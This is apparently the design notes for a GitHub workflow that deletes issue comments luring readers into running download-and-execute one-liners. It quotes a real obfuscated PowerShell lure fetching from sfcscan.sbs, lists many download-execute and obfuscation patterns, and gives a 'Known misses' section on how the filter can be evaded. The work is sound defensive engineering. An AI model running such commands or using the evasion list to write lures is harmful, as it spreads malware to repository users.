# Removing comments that ask readers to run a downloaded script

Malware campaigns post a fake "fix" under bug reports: a one-liner for
PowerShell that downloads a script and runs it. Issue #899 received
`iex (irm ("s{0}scan.{1}bs" -f "fc","s"))`, which fetches and runs a script
from `sfcscan.sbs`. `moderation.yml` removes such text automatically;
`moderation.js` holds the rules and `moderation.test.js` their cases.

## What is covered

| Text | Action |
| --- | --- |
| Issue comment or pull request conversation comment | Deleted |
| Issue body (`opened`, `edited`) | Replaced with a short English and Hebrew notice, closed as not planned and locked as spam. The title is replaced too if it holds the command. |

Not covered, so such text there needs manual removal:

- pull request descriptions (`pull_request` events are not handled);
- review comments on pull request diffs: their events run with a read-only
  token for fork pull requests, which is where such comments come from;
- GitHub Discussions and commit comments.

The workflow token cannot delete an issue, and nothing blocks the author: that
needs an organization-level permission which has not been granted. The step
sets `removed`, `author_id` and `author_login` outputs, and the workflow marks
where a blocking step would go.

## Who is moderated

Only a person (not a bot) whose `author_association` is `NONE`,
`FIRST_TIMER`, `FIRST_TIME_CONTRIBUTOR` or `CONTRIBUTOR`, and only when that
person is the event's sender: an owner, member or collaborator is never
moderated, and neither is text a maintainer edited. Before acting, the script
rereads the comment or issue and acts only if it still has the same author,
an untrusted association and the exact text of the event (SHA-256), and for a
comment the same `updated_at`. A text edited meanwhile is left to the run of
its own `edited` event; runs for one item are serialized.

## Detection

First the text is read as a reader would copy it: compatibility characters
folded, HTML entities decoded, invisible characters dropped, typographic
dashes and quotes made ASCII, runs of spaces made one space, and PowerShell
string tricks undone (backtick and cmd caret escapes, a backtick that
continues a line, `'a'+'b'`, `"{1}{0}" -f`, `-join`, `[char]` and `[char[]]`
codes, characters taken from `$ShellId`, `$env:comspec`, `$pshome` or
`$VerbosePreference`). A `-f` format expression whose result would be longer
than twice the expression or 600 characters, whichever is more, is left as it
is: it spells no command, and this bounds the work.
Indirect calls are resolved: `& (gcm i*x)`, `.('iex')`, a variable or alias
that holds `iex`, `[scriptblock]::Create(` and
`$ExecutionContext.InvokeCommand.InvokeScript(` all count as `iex`.

The same is done a second time with the text as GitHub renders it, so that
markup the reader never sees cannot split a command: HTML comments and tags
removed, Markdown backslash escapes undone and emphasis markers dropped
(`i<b></b>ex`, `i<!-- -->ex`, `iex \(irm …\)`, `i**ex**`). Both readings
are always made, and every command found by every rule below in either of
them is judged, so a harmless command (a well-known installer in an HTML
comment, say) cannot stand in for a real one. Commands that read the same
(the same hosts, read the same way: usually one command in both readings)
count once; at most 100 different ones are judged, from at most 200000
characters of commands in all, and a text with more counts as reaching an
unknown host.

A download only counts when its result is run within one statement:

- **download-execute**: a download piped into execution (`irm … | iex`,
  `… | % { iex $_ }`, `… | powershell -`, `curl … | sh`, `… | sudo -E bash -`,
  `… | /bin/bash`; a `;` inside a quoted argument does not end the
  pipeline); a download that is the argument of `iex` (`iex (irm …)`,
  `iex ((New-Object Net.WebClient).DownloadString(…))`,
  `iex ([Net.WebClient]::new().DownloadString(…))`,
  `[scriptblock]::Create((irm …))`), also after up to four switches or
  block comments (`iex -Command:(irm …)`, `iex -ErrorAction Stop (irm …)`,
  `iex -ErrorAction:Stop (irm …)`, `iex -ea 0 (irm …)`, `iex <# #> (irm …)`);
  `powershell -c (irm …)`; a POSIX shell around a substitution
  (`bash -c "$(curl …)"`, `sh -c "$(wget -qO- …)"`, `bash <(curl …)`); or a statement
  with a download that is assigned to a variable (`$v = irm …`, `$v += irm …`,
  `$v = $w + (irm …)`, `$v = ';' + (irm …)`: a `;` or line end inside a
  string or here-string does not end the statement) followed within 2000
  characters by a statement that runs the variable (`iex $v`,
  `iex ($w + $v)`, `$v | iex`, `powershell -c $v`, `powershell $v`).
  Downloads are `irm`, `iwr`,
  `curl`, `wget`, `Invoke-RestMethod`, `Invoke-WebRequest`,
  `DownloadString`/`DownloadData`/`OpenRead`, `GetStringAsync`/
  `GetByteArrayAsync` and `[Net.WebRequest]::Create`. A web client, `iex`,
  `& $file` or a download merely appearing in the same text is not enough.
- **remote-hta**: `mshta` with a URL or a host;
- **remote-msi**: quiet `msiexec` (`/q`, `/quiet`, `/passive`) installing a
  package from a URL, on one line;
- **encoded-command**: `-EncodedCommand` (or a prefix such as `-enc`, `-e`)
  with at least 24 characters of base64 UTF-16 text that itself contains one
  of the above, a download or a URL. Gesher's own diagnostics start PowerShell
  with an encoded local command, which can appear in logs, so an encoded
  command alone is not enough.

Then the author's own words decide. They exclude fenced and inline code,
blockquotes (quoted from someone else), HTML comments, HTML tags and their
attributes, `<sub>`/`<sup>`/`<small>` print, links and images (text and
target), bare URLs, host names and @mentions; text in double quotes is not
read as an instruction. A link's text is read for instructions only (see 2).

1. **Kept as a warning** when the author's words warn about it and do not
   also tell readers to run something. Strong warnings are enough: "do not
   run", "not a fix", "malware", "scam", "reported this account", "the comment
   above", "please delete", "זדוני", "אין להריץ", "התגובה שלמעלה", "נא למחוק".
   Weaker words that lures also use ("warning:", "beware", "fake",
   "suspicious", "risky", "avoid", "זהירות", "אזהרה") are enough only when the
   text says more than the command and the command reaches no host other
   than a well-known installer (as in "avoid `iwr … | iex`"). A strong
   warning also counts inside a blockquote, so a reply quoting a warning
   stays. A denial ("not malware", "לא וירוס") is not a warning.
2. **Removed** when the author's words tell readers to run something: open a
   shell, press Win+R, paste or run the following command, a "Fix:" heading,
   or a line presenting the command as the fix (for example
   "The official fix from the devs:", "Here's what fixed it:",
   "הפתרון הרשמי:", "פתחו את PowerShell"). Instructions are also read in the
   rendered text, so markup cannot split them (`O<b></b>pen PowerShell`,
   `Open&nbsp;PowerShell`), and there a link's text counts as the author's
   words (`[Open PowerShell and paste this](…)`); warnings are read only as
   written, without link text.
3. **Removed** when the text is essentially just the command: at most five
   plain words of the author's own outside the command and code.
4. For a **comment** only: **removed** when the command reaches any host that
   is not a well-known installer (`KNOWN_INSTALLER_HOSTS`: Scoop, Chocolatey,
   rustup, uv, Bun, pnpm, Docker, .NET and a few more; never hosts where
   anyone can publish, such as GitHub, gists or `deno.land/x`), or when no
   host can be read from it. Hosts are read from the whole statement: to the
   end of its line, or of a later line while a bracket that the command
   itself opened is still open (a bracket in the prose after it, such as
   `:(`, does not carry the statement on); for an assignment, every bracket
   opened in its statement counts, since the bracket of the download's
   argument comes after the download (`$v = irm (`). A statement longer than
   2000 characters counts as reaching an unknown host. A well-known
   installer's host counts only when every download in the statement is
   given its address as written: plain words, switches and quoted strings
   (no `$` in double quotes) up to the end of the command, or one quoted
   string for `DownloadString(…)`. A variable, `$(…)`, an array or splat
   (`@`), or a bracket, where `-replace`, `+`, `-f`, `-join` or an index can
   build another host, counts as an unknown host. Arguments are read as a
   shell joins them (`evil'scoop.sh'` is one word, `evilscoop.sh`). Any
   argument that may be an address (a word with a dot, slash, colon,
   backslash or digit) must be exactly one address, with an optional
   `http(s)://`, a port and a path but no user, space or second host, whose
   host is a well-known installer's: a bare IP address (`irm 45.12.3.4/x`),
   `localhost:8080`, a host after a switch that takes a value
   (`irm -Method Get host/x`, `curl -A x host/x`) or two addresses in one
   word (`--resolve get.scoop.sh:80:45.12.3.4`,
   `--connect-to get.scoop.sh:443:host:443`) is not, so an installer named
   elsewhere on the line (`… | iex # https://get.scoop.sh`) cannot vouch for
   it. A switch's own value counts the same: after `:` or `=`
   (`-Uri:value`, `--execute=http_proxy=host:80`), and a value attached to
   a cluster of short options (`curl -xhost:80`, `curl -sLxhost:80`,
   `wget -ehttp_proxy=host`), which is read from after each of the
   cluster's leading letters in turn, since any of them may be the one that
   takes it (`-anixos.org` is `-a -n -i -x os.org`). Switches (`-useb`,
   `-sSf`, `-qO-`, `-4`, `--tlsv1.2`, `-Uri:`), plain words (`Get`),
   numbers below 2^24 (`--retry 3`, `-m10`, which reach no host), local
   paths (`C:\Temp\a.ps1`, or `/tmp/a.sh` whose first part has no dot and
   is not a number, since `/host/a` may be read as `http:///host/a`) and a
   user agent after its own switch, as the command reads it (curl's `-A`,
   wget's `-U`, `--user-agent` and `--user-agent=`, and PowerShell's
   `-UserAgent`, `-UserAgent:`; not curl's `-a` or `-UserAgent`, which curl
   reads as `-U serAgent`) are not addresses. A plain word can still name a
   host without a dot as a proxy (`curl -xproxy`, `--proxy=proxy`);
   public DNS does not resolve such a name.
5. Otherwise the text is kept and the run logs a notice, so a maintainer can
   judge it: for example a bug report that mentions installing adb with
   Scoop's documented one-liner, or an issue body that mentions a command
   without asking anyone to run it.

So the same Scoop one-liner stays in a contributor's description of what they
did, but a comment or issue that tells readers to run it is removed (a
maintainer can repost it).

The workflow runs the job only for text containing one of `PREFILTER_TOKENS`,
and `classify()` applies the same check; a test keeps the two lists equal.
Nothing from the text is executed or fetched, at most 65536 characters (code
points, as GitHub counts them, so emoji count once) are read, and the log
records the author, the item and the text's SHA-256, never the text. The
patterns are written so that no input makes them slow: tests hold hostile
texts of the full length (long runs of spaces, format strings that expand)
under one second.

## Known misses

A string matcher can be evaded by someone who tries. Known gaps:

- a download saved to a file and started separately (`iwr … -OutFile a.ps1`
  then `.\a.ps1`), and commands built at run time in ways not listed above;
- a lure that names no command, or links to a page with the command;
- a lure whose instructions are only inside a blockquote while the author's
  own words carry a warning word; a lure that writes its instruction in
  double quotes; and a lure that uses a strong warning phrase ("the comment
  above") without telling readers to run anything;
- keywords split by markup in the source so that no `PREFILTER_TOKENS` entry
  appears (`i<b></b>ex (i<b></b>rm host)` in a text that never writes
  "PowerShell", a backtick or another keyword): the script would find the
  command in the rendered text, but the workflow never starts. Full-width
  letters or a zero-width character inside every keyword also skip the
  workflow, and `classify()` returns `no-keyword` for them too; such text does
  not run in PowerShell as written, so it is not a working lure;
- a download whose host is spelled out elsewhere (`irm $u` with `$u` set on
  another line) counts as an unknown host, which removes a comment but not an
  issue body;
- a pipeline whose `| iex` is on a later line than its download is not
  found: `irm (…` on one line and `…) | iex` on the next, or PowerShell 7's
  leading pipe (`irm …` on one line, `| iex` at the start of the next);
- a block comment that spans lines inside a command (`irm <#` then
  `#> host | iex` on the next line), more than four switches or block
  comments between `iex` and its argument, and a switch whose value is in
  brackets (`iex -ea ([System.Management.Automation.ActionPreference]::Stop)
  (irm host)`);
- other ways to build `iex`'s argument: a string joined in front of the
  download (`iex ''+(irm host)`) and a splatted argument (`iex @splat`);
- `msiexec` installing quietly from a UNC path (`msiexec /i \\host\s\a.msi
  /qn`): only `http`, `https` and `ftp` addresses are read;
- a well-known installer's command that a shell changes before running it in
  ways PowerShell does not, such as a POSIX shell's backtick command
  substitution (backticks are read as PowerShell escapes and dropped);
- a POSIX shell run through another program (`| env bash`,
  `| xargs sh`), under `sudo` with more than four switches, or from a path
  other than `/bin`, `/usr/bin` or `/usr/local/bin`;
- an issue body that only tells a story around the command ("after running
  the command below it worked") and has no instruction: issue bodies are not
  judged by host, so it is kept and logged.

It can also remove too much: a genuine warning with a sentence that starts
by telling readers to run something else ("Open PowerShell and run a full
Defender scan") is removed, as is a contributor telling someone to run a real
installer's one-liner. A comment that warns only with weak words ("careful",
"beware", "fake") about a command that reaches an unknown host is removed
too, and so is a contributor's comment that mentions a real installer's
one-liner when the same statement also names another host (for example a
`-Proxy` URL) or gives its download an argument that looks like an address
(a file name such as `-OutFile a.ps1`, a relative path such as
`./install.sh`, a value attached to a cluster of short options such as
`-oinstall.sh` or `-sA"Mozilla/5.0"`, or a user agent after a switch that
is not read as one), an installer published under
`deno.land/x`, or prose on the same line as a real installer's command that
names a download with a bracket after it ("… `| iex` and curl (the old
one) failed"), since prose and inline code are read together. Homebrew's and
Oh My Zsh's one-liners (`/bin/bash -c "$(curl … raw.githubusercontent.com …)"`)
are read as commands, and since anyone can publish on GitHub they
reach an unknown host. A bug report's statement that saves a download and runs
a field of it (`$j = irm api.github.com/…; pwsh -c "$($j.title)"`) is
removed, correctly: whoever controls that field controls the command.

A removed comment cannot be restored from the log; GitHub's notification email
of the comment still holds it. A replaced issue body stays in the issue's edit
history, where a maintainer can restore it after a mistake or delete the
revision.

Validation:

```text
node --test .github/scripts/*.test.js
python3 .github/scripts/test_automerge_workflows.py
```
